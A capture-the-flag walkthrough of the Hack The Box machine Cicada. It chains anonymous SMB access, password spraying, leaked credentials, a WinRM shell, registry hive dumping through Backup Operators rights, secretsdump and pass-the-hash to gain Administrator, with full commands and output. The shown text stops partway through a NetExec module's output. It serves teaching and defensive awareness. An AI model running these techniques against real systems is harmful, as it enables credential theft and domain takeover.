# Cicada HTB Walkthrough

**Ahmad Hanafiah (7anF) — December 20, 2026**

![You have solved Cicada](images/cicada/20-solved.png)

Welcome to another Hack the Box exercise. In this walkthrough I've documented how I owned the **Cicada** machine on Hack The Box. Hack The Box is a cybersecurity platform that helps you bridge knowledge gaps and get ready for real penetration testing work, from the first port scan all the way to the final report. If you're new here, stick around — I'll walk through every step the way I actually did it, including the small mistakes along the way, because that's where most of the learning really happens.

## About the Machine

Cicada is an easy Windows machine built around a small Active Directory environment, and it's one of those boxes that teaches you how much damage you can do without ever firing off a real exploit. The whole thing is a chain of information disclosure. It starts with an anonymous SMB session that lets me read an HR share, where a "welcome" letter kindly hands out the default password for new hires. From there it's classic AD enumeration: I brute-force the domain's RIDs to build a user list, spray that default password, and find one account that never bothered to change it.

That first account doesn't get me far on its own, but it lets me read every user's `description` field — and one of them has literally written their password into it. That second user can read a `DEV` share holding a PowerShell backup script with yet another set of credentials hardcoded in cleartext. Those creds belong to a user in the *Remote Management Users* group, so I get a WinRM shell and the user flag. The final step is the fun part: that same user sits in **Backup Operators** and holds `SeBackupPrivilege`, which is enough to read the registry hives off a domain controller, dump the local Administrator hash, and pass-the-hash straight to a full `Administrator` shell. Overall, Cicada is a well-rounded little AD box that drives home the importance of disabling anonymous access, never reusing or hardcoding passwords, and treating Backup Operators as if it were Domain Admin — because on a DC, it basically is.

## Getting connected and scanning the target

As always, the first step in pwning the Cicada machine is to connect my Kali box to the Hack The Box network over the VPN, then spin up the target. Once it was up I was assigned the IP `10.129.231.149`, so everything from here points at that address.

With the box alive, I kicked things off with an Nmap scan to see which ports and services were exposed:

```bash
nmap -sC -sV -oA nmap/Cicada 10.129.231.149
```

```
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-19 16:58 -0500
Nmap scan report for 10.129.231.149
Host is up (0.15s latency).
Not shown: 988 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-20 04:59:13Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=CICADA-DC.cicada.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:CICADA-DC.cicada.htb
| Not valid before: 2024-08-22T20:24:16
|_Not valid after:  2025-08-22T20:24:16
|_ssl-date: 2026-12-20T05:00:37+00:00; +7h00m55s from scanner time.
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-20T05:00:35+00:00; +7h00m55s from scanner time.
| ssl-cert: Subject: commonName=CICADA-DC.cicada.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:CICADA-DC.cicada.htb
| Not valid before: 2024-08-22T20:24:16
|_Not valid after:  2025-08-22T20:24:16
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-20T05:00:37+00:00; +7h00m55s from scanner time.
| ssl-cert: Subject: commonName=CICADA-DC.cicada.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:CICADA-DC.cicada.htb
| Not valid before: 2024-08-22T20:24:16
|_Not valid after:  2025-08-22T20:24:16
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-20T05:00:35+00:00; +7h00m55s from scanner time.
| ssl-cert: Subject: commonName=CICADA-DC.cicada.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:CICADA-DC.cicada.htb
| Not valid before: 2024-08-22T20:24:16
|_Not valid after:  2025-08-22T20:24:16
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: Host: CICADA-DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 7h00m54s, deviation: 0s, median: 7h00m54s
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
| smb2-time:
|   date: 2026-12-20T04:59:58
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 98.72 seconds
```

![Nmap scan of the Cicada domain controller](images/cicada/01-nmap.png)

The moment I saw this scan I knew I was looking at a domain controller, not just a random Windows host. DNS on 53, Kerberos on 88, LDAP on 389 and 636, the global catalog on 3268/3269, and kpasswd on 464 — that whole spread only shows up on a DC. The certificate and LDAP banners even handed me the naming for free: the host is `CICADA-DC.cicada.htb` and the domain is `cicada.htb`. SMB on 445 has signing required, which is normal for a DC and tells me relay attacks aren't going to be the path here. WinRM on 5985 was the detail I circled, though — if I can land any account that belongs to the right group, that port gives me a shell.

One last thing I noted before moving on was the clock skew of about seven hours. Kerberos is picky about time, and it'll reject tickets if my clock drifts more than a few minutes from the DC, so I made a mental note to sync up before doing anything Kerberos-related.

## Setting up name resolution and fixing the clock

Since so much of AD tooling resolves by hostname, I let NetExec generate the hosts entry for me rather than typing it by hand:

```bash
nxc smb 10.129.231.149 --generate-hosts-file hosts
```

```
SMB         10.129.231.149  445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:None) (Null Auth:True)
```

![NetExec fingerprinting the host and confirming null auth](images/cicada/02-generate-hosts.png)

That single line told me two things I cared about. First, it confirmed the full fingerprint — Windows Server 2022, the `CICADA-DC` name, the `cicada.htb` domain. Second, and far more interesting, it reported `Null Auth: True`, meaning the server accepts anonymous SMB sessions. That's usually the way in on a box like this. I dropped the generated entry into my `/etc/hosts` so the name, FQDN, and domain all resolved to the target:

```
10.129.231.149     CICADA-DC.cicada.htb cicada.htb CICADA-DC
```

Then I dealt with the clock skew I spotted earlier. On an AD network the domain controller is the authoritative time source, so I just pointed `ntpdate` straight at it:

```bash
ntpdate 10.129.231.149
```

```
2026-12-20 00:42:58.971910 (-0500) +97.332223 +/- 0.067903 10.129.231.149 s1 no-leap
CLOCK: time stepped by 97.332223
```

This is one of those small steps that's easy to skip and painful to debug later. Get it wrong and your perfectly valid credentials start failing with Kerberos clock-skew errors for no obvious reason. With my clock now in step with the DC, I moved on to SMB.

## Enumerating SMB as an anonymous user

My first instinct was to list the shares with a bare, fully anonymous session, but that didn't go smoothly:

```bash
nxc smb 10.129.231.149 --shares
```

```
SMB         10.129.231.149  445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.231.149  445    CICADA-DC        [-] Error enumerating shares: STATUS_USER_SESSION_DELETED
```

That `STATUS_USER_SESSION_DELETED` error threw me for a second. What's happening is that the server tears down the pure null session before NetExec can finish walking the shares. The fix is simple once you've seen it before — authenticate as the Guest account instead by passing a junk username with an empty password. It's still basically anonymous access, but the session stays alive long enough to do the work:

```bash
nxc smb 10.129.231.149 -u '.' -p '' --shares
```

```
SMB         10.129.231.149  445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.231.149  445    CICADA-DC        [+] cicada.htb\.: (Guest)
SMB         10.129.231.149  445    CICADA-DC        [*] Enumerated shares
SMB         10.129.231.149  445    CICADA-DC        Share           Permissions            Remark
SMB         10.129.231.149  445    CICADA-DC        -----           -----------            ------
SMB         10.129.231.149  445    CICADA-DC        ADMIN$                                 Remote Admin
SMB         10.129.231.149  445    CICADA-DC        C$                                     Default share
SMB         10.129.231.149  445    CICADA-DC        DEV
SMB         10.129.231.149  445    CICADA-DC        HR              READ
SMB         10.129.231.149  445    CICADA-DC        IPC$            READ                   Remote IPC
SMB         10.129.231.149  445    CICADA-DC        NETLOGON                               Logon server share
SMB         10.129.231.149  445    CICADA-DC        SYSVOL                                 Logon server share
```

![Guest session listing the SMB shares](images/cicada/03-smb-shares.png)

Much better. This time the Guest session held, and I could see the full list of shares. Most of them are the usual defaults, but two stood out: `HR`, which I could read as Guest, and `DEV`, which was listed but gave me no access yet. I made a note of `DEV` for later — these things usually open up once you've got a real account — and headed straight for the `HR` share.

## Looting the HR share

I connected to `HR` with `smbclient` using an empty login and listed what was inside:

```bash
smbclient //10.129.231.149/HR -U ''
```

```
Password for [WORKGROUP\]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Thu Mar 14 08:29:09 2024
  ..                                  D        0  Thu Mar 14 08:21:29 2024
  Notice from HR.txt                  A     1266  Wed Aug 28 13:31:48 2024
```

A single file, `Notice from HR.txt`, sitting right there. Downloading it turned out to be mildly annoying because of the spaces in the filename — my first few attempts kept failing:

```
smb: \> get HR.txt
NT_STATUS_OBJECT_NAME_NOT_FOUND opening remote file \HR.txt
smb: \> get 'Notice from HR.txt'
NT_STATUS_OBJECT_NAME_NOT_FOUND opening remote file \'Notice
```

Single quotes don't behave inside the `smbclient` prompt — it took the leading quote literally and choked on `'Notice`. Double quotes are what it actually wants, and that pulled the file down without complaint:

```
smb: \> get "Notice from HR.txt"
getting file \Notice from HR.txt of size 1266 as Notice from HR.txt (2.1 KiloBytes/sec) (average 2.1 KiloBytes/sec)
smb: \> exit
```

![Downloading Notice from HR.txt with smbclient](images/cicada/04-smbclient-hr.png)

With the file safely on my box, I read it:

```bash
cat "Notice from HR.txt"
```

```
Dear new hire!

Welcome to Cicada Corp! We're thrilled to have you join our team. As part of our security protocols, it's essential that you change your default password to something unique and secure.

Your default password is: Cicada$M6Corpb*@Lp#nZp!8

To change your password:

1. Log in to your Cicada Corp account** using the provided username and the default password mentioned above.
2. Once logged in, navigate to your account settings or profile settings section.
3. Look for the option to change your password. This will be labeled as "Change Password".
4. Follow the prompts to create a new password**. Make sure your new password is strong, containing a mix of uppercase letters, lowercase letters, numbers, and special characters.
5. After changing your password, make sure to save your changes.

Remember, your password is a crucial aspect of keeping your account secure. Please do not share your password with anyone, and ensure you use a complex password.

If you encounter any issues or need assistance with changing your password, don't hesitate to reach out to our support team at support@cicada.htb.

Thank you for your attention to this matter, and once again, welcome to the Cicada Corp team!

Best regards,
Cicada Corp
```

![The HR welcome letter leaking the default password](images/cicada/05-notice-from-hr.png)

And there it was — the default password for new hires, `Cicada$M6Corpb*@Lp#nZp!8`, written in plain text in a share any anonymous user can read. The catch is that a password on its own is useless without a username to go with it. So my next job was obvious: get a list of valid domain users, then spray this password across all of them and see who never followed the instructions in that letter.

## Building a user list and spraying the password

To get usernames, I used NetExec's RID brute-forcing. Even an anonymous Guest session can usually walk the domain's relative IDs and resolve each one back to an account or group name:

```bash
nxc smb 10.129.231.149 -u '.' -p '' --rid-brute
```

```
SMB         10.129.231.149  445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.231.149  445    CICADA-DC        [+] cicada.htb\.: (Guest)
SMB         10.129.231.149  445    CICADA-DC        498: CICADA\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        500: CICADA\Administrator (SidTypeUser)
SMB         10.129.231.149  445    CICADA-DC        501: CICADA\Guest (SidTypeUser)
SMB         10.129.231.149  445    CICADA-DC        502: CICADA\krbtgt (SidTypeUser)
SMB         10.129.231.149  445    CICADA-DC        512: CICADA\Domain Admins (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        513: CICADA\Domain Users (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        514: CICADA\Domain Guests (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        515: CICADA\Domain Computers (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        516: CICADA\Domain Controllers (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        517: CICADA\Cert Publishers (SidTypeAlias)
SMB         10.129.231.149  445    CICADA-DC        518: CICADA\Schema Admins (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        519: CICADA\Enterprise Admins (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        520: CICADA\Group Policy Creator Owners (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        521: CICADA\Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        522: CICADA\Cloneable Domain Controllers (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        525: CICADA\Protected Users (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        526: CICADA\Key Admins (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        527: CICADA\Enterprise Key Admins (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        553: CICADA\RAS and IAS Servers (SidTypeAlias)
SMB         10.129.231.149  445    CICADA-DC        571: CICADA\Allowed RODC Password Replication Group (SidTypeAlias)
SMB         10.129.231.149  445    CICADA-DC        572: CICADA\Denied RODC Password Replication Group (SidTypeAlias)
SMB         10.129.231.149  445    CICADA-DC        1000: CICADA\CICADA-DC$ (SidTypeUser)
SMB         10.129.231.149  445    CICADA-DC        1101: CICADA\DnsAdmins (SidTypeAlias)
SMB         10.129.231.149  445    CICADA-DC        1102: CICADA\DnsUpdateProxy (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        1103: CICADA\Groups (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        1104: CICADA\john.smoulder (SidTypeUser)
SMB         10.129.231.149  445    CICADA-DC        1105: CICADA\sarah.dantelia (SidTypeUser)
SMB         10.129.231.149  445    CICADA-DC        1106: CICADA\michael.wrightson (SidTypeUser)
SMB         10.129.231.149  445    CICADA-DC        1108: CICADA\david.orelious (SidTypeUser)
SMB         10.129.231.149  445    CICADA-DC        1109: CICADA\Dev Support (SidTypeGroup)
SMB         10.129.231.149  445    CICADA-DC        1601: CICADA\emily.oscars (SidTypeUser)
```

![RID brute-force revealing the domain users](images/cicada/06-rid-brute.png)

That dumped the whole directory of accounts and groups. I only cared about the real human users, so I stripped out the built-ins like `Administrator`, `Guest`, `krbtgt`, the machine account `CICADA-DC$`, and everything tagged as a group or alias — `Dev Support`, for example, is a group, not a person. That left me with five names, which I saved into `users.txt`:

```bash
cat users.txt
```

```
john.smoulder
sarah.dantelia
michael.wrightson
david.orelious
emily.oscars
```

![The cleaned user list](images/cicada/07-users-list.png)

Now for the spray. I threw the HR default password at the whole list, and I added the `--users` flag at the same time — that way, the instant one credential turned out to be valid, NetExec would also go ahead and dump the domain's user objects along with their `description` fields in the same run:

```bash
nxc smb 10.129.231.149 -u ./users.txt -p 'Cicada$M6Corpb*@Lp#nZp!8' --users
```

```
SMB         10.129.231.149  445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.231.149  445    CICADA-DC        [-] cicada.htb\john.smoulder:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB         10.129.231.149  445    CICADA-DC        [-] cicada.htb\sarah.dantelia:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB         10.129.231.149  445    CICADA-DC        [+] cicada.htb\michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8
SMB         10.129.231.149  445    CICADA-DC        -Username-                    -Last PW Set-       -BadPW- -Description-
SMB         10.129.231.149  445    CICADA-DC        Administrator                 2024-08-26 20:08:03 0       Built-in account for administering the computer/domain
SMB         10.129.231.149  445    CICADA-DC        Guest                         2024-08-28 17:26:56 0       Built-in account for guest access to the computer/domain
SMB         10.129.231.149  445    CICADA-DC        krbtgt                        2024-03-14 11:14:10 0       Key Distribution Center Service Account
SMB         10.129.231.149  445    CICADA-DC        john.smoulder                 2024-03-14 12:17:29 1
SMB         10.129.231.149  445    CICADA-DC        sarah.dantelia                2024-03-14 12:17:29 1
SMB         10.129.231.149  445    CICADA-DC        michael.wrightson             2024-03-14 12:17:29 0
SMB         10.129.231.149  445    CICADA-DC        david.orelious                2024-03-14 12:17:29 0       Just in case I forget my password is aRt$Lp#7t*VQ!3
SMB         10.129.231.149  445    CICADA-DC        emily.oscars                  2024-08-22 21:20:17 0
SMB         10.129.231.149  445    CICADA-DC        [*] Enumerated 8 local users: CICADA
```

![Spray hits on michael.wrightson and the description-field password leak](images/cicada/08-spray-descriptions.png)

This single command paid off twice. First, `michael.wrightson` accepted the default password — he'd never rotated it, exactly the kind of account a spray is designed to catch. Second, and even better, his access let me read the `description` field on every user, and `david.orelious` had done something I still can't quite believe people do in real life: he wrote his own password into his account description. "Just in case I forget my password is aRt$Lp#7t*VQ!3." Thanks, David.

Michael himself turned out to be a dead end for anything useful, but he was the key that unlocked those descriptions, and that's all I needed from him.

## Moving to david.orelious and the DEV share

David's password didn't give me a shell, but the smart move with any new credential in AD is to re-run your enumeration, because access is granted per-account and you never know what a new identity can see. So I listed the shares again, this time as david:

```bash
nxc smb 10.129.231.149 -u 'david.orelious' -p 'aRt$Lp#7t*VQ!3' --shares
```

```
SMB         10.129.231.149  445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.231.149  445    CICADA-DC        [+] cicada.htb\david.orelious:aRt$Lp#7t*VQ!3
SMB         10.129.231.149  445    CICADA-DC        [*] Enumerated shares
SMB         10.129.231.149  445    CICADA-DC        Share           Permissions            Remark
SMB         10.129.231.149  445    CICADA-DC        -----           -----------            ------
SMB         10.129.231.149  445    CICADA-DC        ADMIN$                                 Remote Admin
SMB         10.129.231.149  445    CICADA-DC        C$                                     Default share
SMB         10.129.231.149  445    CICADA-DC        DEV             READ
SMB         10.129.231.149  445    CICADA-DC        HR              READ
SMB         10.129.231.149  445    CICADA-DC        IPC$            READ                   Remote IPC
SMB         10.129.231.149  445    CICADA-DC        NETLOGON        READ                   Logon server share
SMB         10.129.231.149  445    CICADA-DC        SYSVOL          READ                   Logon server share
```

![DEV share now readable as david.orelious](images/cicada/09-david-shares.png)

There's that `DEV` share again, and now it says `READ`. This is exactly why re-enumerating after every credential matters — the share that was locked to the Guest session opened right up for david. I connected and found a single PowerShell script waiting inside:

```bash
smbclient //10.129.231.149/DEV -U 'david.orelious'
```

```
Password for [WORKGROUP\david.orelious]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Thu Mar 14 08:31:39 2024
  ..                                  D        0  Thu Mar 14 08:21:29 2024
  Backup_script.ps1                   A      601  Wed Aug 28 13:28:22 2024

                4168447 blocks of size 4096. 481753 blocks available
smb: \> get "Backup_script.ps1"
getting file \Backup_script.ps1 of size 601 as Backup_script.ps1 (1.0 KiloBytes/sec) (average 1.0 KiloBytes/sec)
smb: \> exit
```

I pulled the script down and read through it:

```bash
cat Backup_script.ps1
```

```powershell
$sourceDirectory = "C:\smb"
$destinationDirectory = "D:\Backup"

$username = "emily.oscars"
$password = ConvertTo-SecureString "Q!3@Lp#M6b*7t*Vt" -AsPlainText -Force
$credentials = New-Object System.Management.Automation.PSCredential($username, $password)
$dateStamp = Get-Date -Format "yyyyMMdd_HHmmss"
$backupFileName = "smb_backup_$dateStamp.zip"
$backupFilePath = Join-Path -Path $destinationDirectory -ChildPath $backupFileName
Compress-Archive -Path $sourceDirectory -DestinationPath $backupFilePath
Write-Host "Backup completed successfully. Backup file saved to: $backupFilePath"
```

![Backup_script.ps1 with emily.oscars credentials hardcoded](images/cicada/10-backup-script.png)

And just like that, a third set of credentials. The script authenticates as `emily.oscars` with the password `Q!3@Lp#M6b*7t*Vt` baked right into it. The `ConvertTo-SecureString ... -AsPlainText -Force` line is almost funny — it's wrapping a plaintext password in a "secure string" object while the plaintext sits in the file for anyone with read access to see.

## Getting a shell as emily.oscars

Before jumping into a shell I wanted to know what emily's credentials were actually good for. I checked them against WinRM directly (in NetExec the protocol is the subcommand, so it's `nxc winrm`, not an `--winrm` flag on the SMB module):

```bash
nxc winrm 10.129.231.149 -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt'
```

```
WINRM       10.129.231.149  5985   CICADA-DC        [*] Windows Server 2022 Build 20348 (name:CICADA-DC) (domain:cicada.htb)
WINRM       10.129.231.149  5985   CICADA-DC        [+] cicada.htb\emily.oscars:Q!3@Lp#M6b*7t*Vt (Pwn3d!)
```

![NetExec confirming WinRM access as emily.oscars](images/cicada/11-winrm-pwned.png)

That `(Pwn3d!)` is exactly what I was hoping for — it means emily is in the *Remote Management Users* group and can log in over WinRM. I fired up Evil-WinRM and got my shell:

```bash
evil-winrm -i 10.129.231.149 -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt'
```

```
*Evil-WinRM* PS C:\Users\emily.oscars.CICADA> cd Desktop
*Evil-WinRM* PS C:\Users\emily.oscars.CICADA\Desktop> ls


    Directory: C:\Users\emily.oscars.CICADA\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar---        12/19/2026   8:56 PM             34 user.txt
```

![User flag on emily's desktop](images/cicada/12-user-flag.png)

Hurray!!! There's `user.txt` sitting on emily's desktop. I read it and grabbed the user flag — the first official milestone on this machine. With the foothold secured, it was time to turn toward root.

## Privilege escalation with SeBackupPrivilege

The first thing I always do with a new shell is check who I am and what I can do, so I ran `whoami /all`:

```powershell
*Evil-WinRM* PS C:\Users\emily.oscars.CICADA> whoami /all
```

```
USER INFORMATION
----------------

User Name           SID
=================== =============================================
cicada\emily.oscars S-1-5-21-917908876-1423158569-3159038727-1601


GROUP INFORMATION
-----------------

Group Name                                 Type             SID          Attributes
========================================== ================ ============ ==================================================
Everyone                                   Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Backup Operators                   Alias            S-1-5-32-551 Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users            Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
BUILTIN\Certificate Service DCOM Access    Alias            S-1-5-32-574 Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                       Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication           Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level       Label            S-1-16-12288


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeBackupPrivilege             Back up files and directories  Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled


USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
```

![whoami /all showing Backup Operators and SeBackupPrivilege](images/cicada/13-whoami-all.png)

This is the jackpot. Emily is a member of **Backup Operators**, and that membership comes with `SeBackupPrivilege` and `SeRestorePrivilege`, both enabled. On a domain controller this is effectively game over, and it's worth taking a second to understand why.

Windows keeps local account secrets in the registry, and those registry hives live on disk under `C:\Windows\System32\config\`. The two I care about are **SAM** and **SYSTEM**. The SAM hive (Security Account Manager) holds the local usernames and their NT password hashes, including the local Administrator. The SYSTEM hive holds the boot key — sometimes called the syskey — which is needed to decrypt the hashes stored in SAM. One is useless without the other: SAM has the loot, SYSTEM has the key to unlock it. Normally not even Administrator can read these files while Windows is running, because they're locked by the kernel and protected by their file permissions.

That's exactly the protection `SeBackupPrivilege` is designed to step around. The privilege exists so backup software can read every file on the system regardless of its ACLs — it grants a special backup read right that bypasses the normal permission check entirely. `reg save` honors that privilege, so a Backup Operator can calmly export `HKLM\SAM` and `HKLM\SYSTEM` to files they control without ever being an administrator. After that it's just offline hash extraction. So I made a working directory on the target and saved both hives:

```powershell
*Evil-WinRM* PS C:\Users\emily.oscars.CICADA> cd C:\
*Evil-WinRM* PS C:\> mkdir C:\Temp


    Directory: C:\


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----        12/19/2026   9:29 PM                Temp


*Evil-WinRM* PS C:\> reg save hklm\sam  C:\Temp\sam
The operation completed successfully.

*Evil-WinRM* PS C:\> reg save hklm\system C:\Temp\system
The operation completed successfully.
```

![Saving the SAM and SYSTEM hives with reg save](images/cicada/14-reg-save-hives.png)

Both saved without a hitch. Next I pulled them back to my Kali box over the Evil-WinRM session using the built-in `download` command:

```powershell
*Evil-WinRM* PS C:\Temp> download sam  sam
Info: Downloading C:\Temp\sam to sam
Info: Download successful!

*Evil-WinRM* PS C:\Temp> download system system
Info: Downloading C:\Temp\system to system
Info: Download successful!
```

![Downloading the hives to Kali](images/cicada/15-download-hives.png)

I always double-check the transfer completed, because a truncated hive will waste your time later. The SYSTEM hive is big — around 18 MB here — which is a good sign it came down in full:

```bash
ls -la
```

```
total 18192
drwxrwxr-x 3 root root     4096 Dec 20 00:31  .
drwxrwxr-x 3 root root     4096 Dec 19 16:57  ..
-rw-r--r-- 1 root root      601 Dec 19 17:22  Backup_script.ps1
-rw-rw-r-- 1 root root      103 Dec 19 17:23  creds.txt
-rw-rw-r-- 1 root root       61 Dec 19 17:03  hosts
drwxrwxr-x 2 root root     4096 Dec 19 16:58  nmap
-rw-r--r-- 1 root root     1266 Dec 19 17:14 'Notice from HR.txt'
-rw-rw-r-- 1 root root    49152 Dec 20 00:31  sam
-rw-rw-r-- 1 root root 18542592 Dec 20 00:34  system
-rw-rw-r-- 1 root root       75 Dec 19 17:19  users.txt
```

![Both hives present on the local machine](images/cicada/16-hives-local.png)

Both files were there and the right size. Now I handed them to `impacket-secretsdump`, which reads the boot key out of SYSTEM, uses it to decrypt SAM, and prints the local hashes:

```bash
impacket-secretsdump -sam sam -system system LOCAL
```

```
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Target system bootKey: 0x3c2b033757a49110a9ee680b46e8d620
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b87e7c93a3e8a0ea4a581937016f341:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Cleaning up...
```

![secretsdump extracting the local Administrator hash](images/cicada/17-secretsdump.png)

There's the prize: the local Administrator's NT hash, `2b87e7c93a3e8a0ea4a581937016f341`. I didn't even need to crack it. NTLM lets me authenticate with the hash as if it were the password, so I passed it straight to Evil-WinRM and logged in as Administrator:

```bash
evil-winrm -i 10.129.231.149 -u 'Administrator' -H '2b87e7c93a3e8a0ea4a581937016f341'
```

```
*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami
cicada\administrator
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ..
*Evil-WinRM* PS C:\Users\Administrator> cd Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> ls


    Directory: C:\Users\Administrator\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar---        12/19/2026   8:56 PM             34 root.txt
```

![Pass-the-hash as Administrator and the root flag](images/cicada/18-root-flag.png)

`cicada\administrator`, and `root.txt` right there on the desktop. Hurray!!! That's the root flag, and with it the machine is officially pwned.

## A faster way to the same hash

Before I wrapped up, I wanted to mention a shortcut, because everything from "dump the hives" onward can actually be collapsed into a single NetExec command. The `backup_operator` module abuses the exact same `SeBackupPrivilege` remotely — it kicks off RemoteRegistry, saves SAM, SYSTEM and SECURITY to SYSVOL, pulls them back, and dumps the hashes, all in one go:

```bash
nxc smb 10.129.231.149 -u emily.oscars -p 'Q!3@Lp#M6b*7t*Vt' -M backup_operator
```

```
SMB         10.129.231.149  445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.231.149  445    CICADA-DC        [+] cicada.htb\emily.oscars:Q!3@Lp#M6b*7t*Vt
BACKUP_O... 10.129.231.149  445    CICADA-DC        [*] Triggering RemoteRegistry to start through named pipe...
BACKUP_O... 10.129.231.149  445    CICADA-DC        Saved HKLM\SAM to \\10.129.231.149\SYSVOL\SAM_kEIewNzV
BACKUP_O... 10.129.231.149  445    CICADA-DC        Saved HKLM\SYSTEM to \\10.129.231.149\SYSVOL\SYSTEM_kEIewNzV
BACKUP_O... 10.129.231.149  445    CICADA-DC        Saved HKLM\SECURITY to \\10.129.231.149\SYSVOL\SECURITY_kEIewNzV
SMB         10.129.231.149  445    CICADA-DC        [*] Copying "SAM_kEIewNzV" to "/root/.nxc/logs/CICADA-DC_10.129.231.149_2026-12-20_003601.SAM"
